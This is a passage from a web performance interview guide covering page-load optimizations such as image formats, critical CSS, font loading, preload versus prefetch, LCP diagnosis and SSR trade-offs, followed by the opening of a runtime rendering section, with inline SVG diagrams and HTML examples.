  <rect x="14" y="184" width="36" height="20" fill="var(--accent)" fill-opacity="0.6"/>
  <text x="58" y="198" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">120 KB</text>
  <text x="200" y="229" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Example sizes. The first two happen at build time,</text>
  <text x="200" y="246" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">compression happens in transfer.</text>
</svg>
```

The confusion to avoid: minification ≠ compression. Minification changes the *content* (permanent, build-time); compression changes the *encoding* (transparent, request-time). You want all three, and tree-shaking is why you author in ESM and import narrowly (`import { debounce } from 'lodash-es'`, not `import _ from 'lodash'`).

### Q7. How do you optimize images for loading, and why do they matter so much?

Images are usually the **largest bytes** on a page and frequently the **LCP element**, so they're high-leverage. The toolkit:

- **Modern formats** — serve **AVIF** or **WebP** instead of JPEG/PNG; often 30–50% smaller at equal quality. Use `<picture>` with fallbacks:
  ```html
  <picture>
    <source srcset="hero.avif" type="image/avif">
    <source srcset="hero.webp" type="image/webp">
    <img src="hero.jpg" alt="..." width="1200" height="600">
  </picture>
  ```
- **Responsive images** — `srcset` + `sizes` so a phone downloads a 400px image, not the desktop's 1600px one:
  ```html
  <img srcset="img-400.jpg 400w, img-800.jpg 800w, img-1600.jpg 1600w"
       sizes="(max-width: 600px) 400px, 800px" src="img-800.jpg" alt="...">
  ```
- **Right-size and compress** — never ship a 4000px photo displayed at 400px. Compress to a sensible quality.
- **`loading="lazy"`** below the fold; **`fetchpriority="high"`** (and `preload`) for the LCP image above it.
- **Always set `width`/`height`** (or `aspect-ratio`) to reserve space and prevent layout shift (CLS — cross-ref the layout topic).

The payoff: because images dominate bytes and often *are* the LCP element, format + responsive sizing is frequently the single biggest LCP win on a content page.

### Q8. What does "render-blocking" mean and how do you eliminate it?

A **render-blocking** resource prevents the browser from painting until it's downloaded and processed. Two culprits:

**CSS** — *all* stylesheets in `<head>` are render-blocking by default, because the browser needs the complete CSSOM before it can build the render tree and paint (it won't show unstyled content, then restyle). A large or slow-loading stylesheet delays first paint even when the DOM is ready.

**Synchronous JavaScript** — a plain `<script>` blocks the *parser* (halts DOM construction) while it downloads and runs.

Eliminating it:
- **Inline critical CSS** — extract the minimal above-the-fold CSS and put it inline in `<head>`, so first paint needs no CSS round trip. Load the full stylesheet asynchronously:
  ```html
  <style>/* critical above-the-fold CSS */</style>
  <link rel="preload" href="/full.css" as="style" onload="this.rel='stylesheet'">
  ```
- **`defer`/`async` scripts** so they never block parsing (see Q2).
- **Remove unused CSS** — ship only what the page uses (per-route CSS, PurgeCSS-style tools) so the blocking CSSOM is small.
- **Split CSS by media** — `media="print"` or media queries make non-matching stylesheets non-blocking.

The goal is a fast path to first paint: small inline critical CSS, non-blocking scripts, and the heavy stuff loaded out of band.

### Q9. Walk me through diagnosing and cutting a page's load time. (The core scenario.)

Never optimize blind — **measure, prioritize, fix, re-measure**.

**1. Measure.** Run Lighthouse *and* look at field/RUM data (lab ≠ real users on real networks). Identify the **LCP element** and its **TTFB/FCP/LCP** numbers. Open the DevTools **Network waterfall** and **Performance** panel.

**2. Find the critical path.** Ask: what blocks first paint, and what blocks the LCP element? Look for render-blocking CSS, sync scripts, a serialized request chain, a huge JS bundle parsing on the main thread, an unoptimized LCP image.

**3. Fix by impact:**
- **Slow TTFB?** → CDN/edge caching, kill redirect chains (mostly backend — cross-ref HTTP & Networking).
- **Render-blocking CSS/JS?** → inline critical CSS, `defer` scripts (Q8).
- **LCP image slow?** → modern format, right-size, `preload` + `fetchpriority="high"`, *don't* lazy-load it (Q7).
- **Huge bundle?** → code-split by route, tree-shake, lazy-load heavy features (Q5).
- **Serialized requests?** → `preload`/`preconnect`, parallelize data fetches (waterfall flattening).
- **Uncompressed assets?** → enable brotli, verify `Content-Encoding`.
- **Repeat-visit slowness?** → content-hash + long `max-age` caching (cross-ref Browser Caching).

**4. Re-measure** to confirm the metric moved and you didn't regress another.

The senior signal is the *order*: measure first, target the critical path, sequence by impact, verify. Reciting optimizations without measuring is the junior tell.

### Q10. Why can shipping less JavaScript matter more than any other optimization?

JavaScript is uniquely expensive because it costs **three times**, not once:

1. **Download** — bytes over the network (compression helps here).
2. **Parse & compile** — the JS engine (V8) must parse and compile the source before running it; this is CPU work on the **main thread** (cross-ref the JS-engine topic).
3. **Execute** — running it (framework init, hydration) blocks the main thread, delaying interactivity.

Compare to an image, which only costs download + decode (often off-thread) and never blocks interactivity. A 200KB image and 200KB of JS are not equivalent — the JS additionally taxes the CPU, and on a low-end mobile device parse+execute can dwarf the download time.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 252" role="img" aria-label="An image costs download and decode, JavaScript costs download, parse and execute, and a cached copy still parses and executes" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">200 KB of image is not 200 KB of JavaScript</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Image</text>
  <rect x="14" y="50" width="110" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="69.0" y="68.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download</text>
  <rect x="128" y="50" width="60" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="158.0" y="68.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">decode</text>
  <text x="198" y="68" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">often off the main thread</text>
  <text x="14" y="104" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">JavaScript, first visit</text>
  <rect x="14" y="112" width="110" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="69.0" y="130.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download</text>
  <rect x="128" y="112" width="116" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="186.0" y="130.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">parse, compile</text>
  <rect x="248" y="112" width="138" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="317.0" y="130.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">execute</text>
  <text x="14" y="166" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">JavaScript, from the HTTP cache</text>
  <rect x="14" y="174" width="110" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="69.0" y="192.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">skipped</text>
  <rect x="128" y="174" width="116" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="186.0" y="192.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">parse, compile</text>
  <rect x="248" y="174" width="138" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="317.0" y="192.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">execute</text>
  <text x="257" y="218" text-anchor="middle" font-size="11.5" fill="var(--accent)">main thread busy, no clicks handled</text>
  <text x="200" y="244" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Caching saves the download only. Not to scale.</text>
</svg>
```

This is why:
- **Hydration** is costly (cross-ref Rendering Strategies) — you ship the framework *and* re-run it on the client to attach behavior to server HTML, creating a gap between "looks ready" (FCP) and "is interactive" (TTI/INP).
- **Bundle size budgets** exist and **tree-shaking/splitting** are high-value.
- Caching doesn't fully save you: the HTTP cache skips the *download* on repeat visits but the browser still **parses and executes** the JS every load.

The lesson: the cheapest JavaScript is the JavaScript you don't ship. Cutting or deferring JS moves *both* loading and interactivity metrics, which is why it's often the highest-leverage optimization.

### Q11. How would you optimize web font loading?

Fonts are a classic hidden bottleneck: they're often discovered *late* (referenced deep in CSS), they're on a *cross-origin* host, and mishandling them causes invisible text (FOIT) or layout shift.

Tactics:
- **`font-display: swap`** in `@font-face` — show fallback text immediately, swap in the web font when it loads. Avoids invisible text (FOIT); the tradeoff is a flash of unstyled text (FOUT) and possible shift — mitigate with size-adjusted fallbacks (`size-adjust`, `ascent-override`).
- **`preload` the critical font** — because fonts are discovered only after CSS parses, `<link rel="preload" as="font" crossorigin>` starts the fetch early, flattening the CSS→font waterfall (cross-ref HTTP & Networking). Note `crossorigin` is required even same-origin for fonts.
- **`preconnect`** to the font origin if using a third-party font host.
- **Use WOFF2** — already brotli-compressed, smallest format, universally supported. Don't serve legacy TTF/EOT.
- **Subset** — ship only the glyphs/weights you use (Latin subset, the two weights you actually render), not the full family.
- **Self-host** where possible — collapses the third-party origin (extra DNS/TCP/TLS) into your own, enabling connection reuse and better caching control.

The combined effect: text is never invisible, the font fetch starts early, and the file is as small as possible — improving both FCP and CLS.

### Q12. What's the difference between `preload` and `prefetch`, concretely?

Both fetch a resource before it's requested by the page, but for different *timeframes* and *priorities*:

| | `preload` | `prefetch` |
|---|---|---|
| For | **Current** page | A **future** navigation |
| Priority | High | Lowest (idle only) |
| Timing | Immediately | When browser is idle |
| Use case | LCP image, critical font, critical chunk | Next likely route's JS/data |
| Risk if wrong | Wastes bandwidth *now*, delays real critical resource | Wasted bytes for a page never visited |

**`preload`** says "I need this on *this* page and you'll discover it too late — get it now." Example: a font buried in CSS, or the LCP hero image. It competes for current bandwidth, so preload *only* the few critical-path resources.

**`prefetch`** says "the user will *probably* go here next — grab it while idle so it's instant when they do." Example: prefetching the product-detail route's chunk when a user hovers a product card, or the next step of a checkout flow. Low priority, so it never steals bandwidth from the current page.

The mistake is using `preload` for future needs (you steal current-page bandwidth) or `prefetch` for current needs (too low priority to help now). Match the hint to *when* you need the resource: now → preload, next → prefetch.

### Q13. What is critical CSS and how do you implement it without breaking things?

**Critical CSS** is the minimal subset of CSS needed to render **above-the-fold** content, inlined directly in the `<head>` so first paint doesn't wait on an external stylesheet round trip (recall all `<head>` CSS is render-blocking — Q1/Q8).

Implementation:
```html
<head>
  <style>
    /* critical: header, hero, above-the-fold layout only */
    body{margin:0}.hero{...}.nav{...}
  </style>
  <!-- full stylesheet loaded non-blocking -->
  <link rel="preload" href="/full.css" as="style" onload="this.rel='stylesheet'">
  <noscript><link rel="stylesheet" href="/full.css"></noscript>
</head>
```

The inline critical CSS lets the browser paint the visible content immediately; the full stylesheet loads asynchronously and upgrades the rest as the user scrolls.

Pitfalls to manage:
- **Extraction must be automated** — tools (Critical, Critters, or framework build steps) compute the above-the-fold rules per template; hand-maintaining it rots fast.
- **Keep it small** — inlined CSS isn't cached separately and bloats every HTML response; only truly above-the-fold rules belong inline.
- **The `<noscript>` fallback** ensures the stylesheet still loads if JS is disabled (the `onload` swap needs JS).
- Beware **layout shift** if the async CSS restyles above-the-fold elements — the critical set must fully cover what's visible.

Done right it directly improves FCP/LCP by removing a render-blocking round trip from the critical path; done carelessly it bloats HTML or causes flashes.

### Q14. A page's LCP is 5 seconds. How do you approach fixing it?

LCP (Largest Contentful Paint) measures when the largest above-the-fold element renders. 5s is poor (target ≤2.5s). Diagnose the LCP by its **four sub-parts** — fix the dominant one:

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 222" role="img" aria-label="LCP is server time, load delay, load time and render delay in a row, each with its own fix" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">The four parts of LCP</text>
  <rect x="10" y="58" width="93" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="56.5" y="79.2" text-anchor="middle" font-size="12" font-weight="600" fill="currentColor">TTFB</text>
  <text x="56" y="132" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">CDN or edge</text>
  <text x="56" y="148" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">cache, fewer</text>
  <text x="56" y="164" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">redirects</text>
  <rect x="105" y="58" width="93" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="151.5" y="79.2" text-anchor="middle" font-size="12" font-weight="600" fill="currentColor">load delay</text>
  <text x="151" y="132" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">preload, high</text>
  <text x="151" y="148" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">priority,</text>
  <text x="151" y="164" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">never lazy</text>
  <rect x="200" y="58" width="93" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="246.5" y="79.2" text-anchor="middle" font-size="12" font-weight="600" fill="currentColor">load time</text>
  <text x="246" y="132" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">AVIF or WebP,</text>
  <text x="246" y="148" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">right size,</text>
  <text x="246" y="164" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">srcset</text>
  <rect x="295" y="58" width="93" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="341.5" y="79.2" text-anchor="middle" font-size="12" font-weight="600" fill="currentColor">render delay</text>
  <text x="341" y="132" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">critical CSS,</text>
  <text x="341" y="148" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">less JS, or</text>
  <text x="341" y="164" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">server render</text>
  <text x="10" y="48" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">navigation</text>
  <text x="388" y="48" text-anchor="end" font-size="11.5" fill="var(--accent)">largest element paints</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="10.0,102.0 383.0,102.0"/>
  <path d="M390.0,102.0L383.0,106.0L383.0,98.0Z" fill="var(--accent)"/>
  <text x="200" y="197" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Find the part that dominates and fix that one first.</text>
  <text x="200" y="214" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Widths here are equal only for the drawing.</text>
</svg>
```

1. **TTFB** (server/network) — if the HTML itself is slow to arrive, nothing downstream can be fast. Fix with CDN/edge caching, kill redirects, faster server rendering. Cross-ref HTTP & Networking.
2. **Resource load delay** — the LCP element (usually an image) is *discovered late* or *low priority*. Fix: `preload` it, add `fetchpriority="high"`, ensure it's **not** `loading="lazy"`, put it in the initial HTML (not injected by JS).
3. **Resource load time** — the LCP image is too big. Fix: modern format (AVIF/WebP), right-size, responsive `srcset`, compress. Often the biggest single win.
4. **Render delay** — the element is downloaded but can't paint because the main thread is blocked (render-blocking CSS, a huge JS bundle parsing, or it's client-rendered so it waits for hydration). Fix: inline critical CSS, defer/split JS, or server-render the LCP content.

The method: open DevTools/Lighthouse, find *which* sub-part dominates (the LCP breakdown shows it), and attack that one. A common real case: the LCP image is injected by a JS framework after hydration → it can't even *start* loading until a 500KB bundle downloads and runs. Fix = put a real `<img>` in the initial HTML with `preload`. Don't scatter-fix; find the dominant sub-part.

### Q15. When is server-side rendering a *loading* optimization, and what does it cost?

**SSR** (cross-ref Rendering Strategies) renders the page's HTML on the server so the browser receives **content in the initial response** rather than an empty shell it must fill with JS.

Why it helps loading:
- **Fast FCP/LCP** — real content paints as soon as the HTML arrives, no waiting for a JS bundle to download, parse, execute, and *then* render. For a CSR app, the user stares at a blank page until the bundle boots; SSR shows content immediately.
- **SEO/social** — crawlers and link previews get real HTML without executing JS.

The cost — **hydration**:
- The client still downloads the framework JS and re-runs it to attach event listeners to the server HTML. Until hydration completes, the page **looks ready but isn't interactive** — a gap between FCP/LCP (good) and TTI/INP (potentially bad). Clicks may do nothing.
- You've improved *paint* metrics but risk *interaction* metrics if the bundle is large — the "uncanny valley" of a page that looks done but ignores input.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 264" role="img" aria-label="Client rendering shows nothing until the bundle has run, server rendering paints early but is inert until hydration ends" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">SSR moves the paint, not the JavaScript</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Client rendering</text>
  <rect x="14" y="52" width="62" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="45.0" y="71.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">HTML</text>
  <rect x="80" y="52" width="116" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="138.0" y="71.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download JS</text>
  <rect x="200" y="52" width="96" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="248.0" y="71.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">run, render</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="298.0,104.0 298.0,89.0"/>
  <path d="M298.0,82.0L302.0,89.0L294.0,89.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="290" y="102" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">blank until here, then usable</text>
  <text x="14" y="138" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Server rendering</text>
  <rect x="14" y="148" width="62" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="45.0" y="167.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">HTML</text>
  <rect x="80" y="148" width="116" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="138.0" y="167.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download JS</text>
  <rect x="200" y="148" width="96" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="248.0" y="167.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">hydrate</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="78.0,200.0 78.0,185.0"/>
  <path d="M78.0,178.0L82.0,185.0L74.0,185.0Z" fill="var(--accent)"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="298.0,200.0 298.0,185.0"/>
  <path d="M298.0,178.0L302.0,185.0L294.0,185.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="78" y="214" text-anchor="middle" font-size="11.5" fill="var(--accent)">content shows</text>
  <text x="298" y="214" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">clicks work</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="93.0,194.0 283.0,194.0"/>
  <path d="M290.0,194.0L283.0,198.0L283.0,190.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M86.0,194.0L93.0,190.0L93.0,198.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="188" y="210" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">looks ready, is not</text>
  <text x="200" y="239" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Less client JavaScript shortens the gap.</text>
  <text x="200" y="256" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Not to scale.</text>
</svg>
```

Mitigations that show senior awareness: **streaming SSR** (send HTML in chunks as it's ready), **islands/partial hydration** (only hydrate interactive components, ship less JS), **SSG/ISR** (render at build time and serve from the edge for the best TTFB), and **progressive hydration**. The honest framing: SSR trades a JS-download-blocked first paint for a hydration-blocked first interaction — worth it when content-visibility matters most, but only fully paid off when you also keep the client JS lean.

### Q16. Give a prioritized checklist for making first load fast, and explain the ordering.

Ordered by typical impact-per-effort, because prioritization *is* the skill:

**1. Measure first.** Lighthouse + RUM, identify LCP element and critical path. Everything below is chosen from what the measurement shows — never optimize blind.

**2. Fix the critical path to first paint.**
- Inline critical CSS; make the full stylesheet non-blocking.
- `defer`/`async` all scripts so nothing blocks parsing.
- These unblock *paint* and usually move FCP/LCP the most for the least work.

**3. Optimize the LCP element.**
- If it's an image: modern format, right-size, `preload` + `fetchpriority="high"`, not lazy-loaded.
- If it's text: ensure the font doesn't cause invisible text (`font-display: swap` + preload).

**4. Cut and defer JavaScript.**
- Code-split by route, tree-shake, lazy-load heavy features. JS costs download + parse + execute, so this moves both loading *and* interactivity.

**5. Shrink the transfer.**
- Brotli/gzip compression (verify it's on), minification. Cheap, broad wins.

**6. Flatten the request waterfall.**
- `preconnect` critical origins, `preload` late-discovered critical resources, parallelize data fetches.

**7. Make repeat visits instant.**
- Content-hash filenames + `max-age=immutable`; consider a Service Worker (cross-ref Browser Caching).

**8. Speculatively prefetch** the next likely route for instant navigation.

The ordering logic: unblock paint before shrinking bytes, fix the *measured* dominant cost before the theoretical ones, and treat first-visit (steps 2–6) and repeat-visit (step 7) as separate wins. A candidate who recites this list *in impact order and ties each step to a metric* is giving the senior answer.
## Web Performance — Runtime & Rendering

### Summary

**What this topic covers**

Loading fast is half the battle; the other half is staying fast once the page is up. This topic is about **runtime performance** — keeping an already-loaded page smooth under scrolling, typing, animating, and data updates. Three concern areas: (1) the **rendering pipeline at runtime** — reflow (layout) vs repaint vs composite, what each costs, and which DOM operations trigger which; (2) the **main-thread economy** — the 16.6ms frame budget at 60fps, long tasks and how to break them up, `requestAnimationFrame`, and keeping input responsive; and (3) **not leaking** — memory leaks from detached DOM nodes, forgotten listeners and timers, and closures, plus how to find them in DevTools. Alongside these sit the everyday runtime tools: **debounce vs throttle**, **list virtualization/windowing**, and **GPU-accelerated compositing** via `transform`/`opacity`. The 16 questions here are the ones interviewers use to separate people who've *shipped* a janky-scroll fix from people who've only read about it. Loading-side performance (critical path, resource hints, code splitting) lives in the loading topic; measurement (Core Web Vitals) is its own topic.

**Mental model**

Picture the browser's main thread as a single worker doing everything: running your JavaScript, recalculating layout, painting pixels, and firing events. It gets roughly **16.6 milliseconds per frame** to produce a new frame at 60fps (`1000 / 60`). Inside that budget it must run any pending JS (event handlers, timers, rAF callbacks), then — if the DOM or styles changed — recalculate **layout** (where every box goes), **paint** (fill in pixels into layers), and **composite** (assemble layers on the GPU). If your JavaScript hogs the thread for 50ms, three frames are skipped and the page visibly stutters; if a click handler runs for 300ms, the whole UI freezes because nothing else can run. So runtime performance is really **main-thread scheduling**: do less work per frame, do it at the right time (batch DOM writes, use rAF), push heavy CPU work to a Web Worker, and prefer the cheap parts of the pipeline (composite) over the expensive ones (layout). Memory is the same thread's other liability — leaks grow the heap, GC pauses get longer, and eventually the tab crashes.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 291" role="img" aria-label="Frames of 16.6 milliseconds: work that fits gives a frame each time, one 50 millisecond task covers three frames which are dropped" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">The frame budget: 16.6 ms at 60 fps</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="50" text-anchor="start">Work fits: a new frame every time</text>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="14,60 14,112"/>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="14,176 14,228"/>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="107,60 107,112"/>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="107,212 107,228"/>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="200,60 200,112"/>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="200,212 200,228"/>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="293,60 293,112"/>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="293,176 293,228"/>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="386,60 386,112"/>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="386,176 386,228"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="17" y="68" width="30" height="24" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="32" y="84" text-anchor="middle">JS</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="49" y="68" width="36" height="24" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="67" y="84" text-anchor="middle">draw</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="60" y="110" text-anchor="middle">16.6 ms</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="110" y="68" width="30" height="24" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="125" y="84" text-anchor="middle">JS</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="142" y="68" width="36" height="24" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="160" y="84" text-anchor="middle">draw</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="153" y="110" text-anchor="middle">16.6 ms</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="203" y="68" width="30" height="24" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="218" y="84" text-anchor="middle">JS</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="235" y="68" width="36" height="24" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="253" y="84" text-anchor="middle">draw</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="246" y="110" text-anchor="middle">16.6 ms</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="296" y="68" width="30" height="24" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="311" y="84" text-anchor="middle">JS</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="328" y="68" width="36" height="24" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="346" y="84" text-anchor="middle">draw</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="339" y="110" text-anchor="middle">16.6 ms</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="132" text-anchor="middle">draw = style, layout, paint, composite</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="166" text-anchor="start">One 50 ms task: three frames skipped</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="17" y="184" width="276" height="24" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="155" y="200" text-anchor="middle">one long JavaScript task</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="300" y="184" width="36" height="24" rx="3"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="318" y="200" text-anchor="middle">draw</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="60" y="226" text-anchor="middle">no frame</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="153" y="226" text-anchor="middle">no frame</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="246" y="226" text-anchor="middle">no frame</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="250" text-anchor="middle">Clicks wait too. Split the task, or move CPU work</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="265" text-anchor="middle">to a Web Worker. Changing only transform or</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="280" text-anchor="middle">opacity can skip layout and paint.</text>
</svg>
```

**Key terms**

- **Reflow (layout)** — recalculating the geometry (position/size) of elements. The most expensive step; a change to one element can force layout of its subtree or the whole document.
- **Repaint** — filling pixels for already-positioned elements (colour, background, visibility changes). Cheaper than reflow but still on the main thread.
- **Composite** — assembling painted layers on the GPU. Cheapest; `transform` and `opacity` changes can be composite-only, skipping layout and paint.
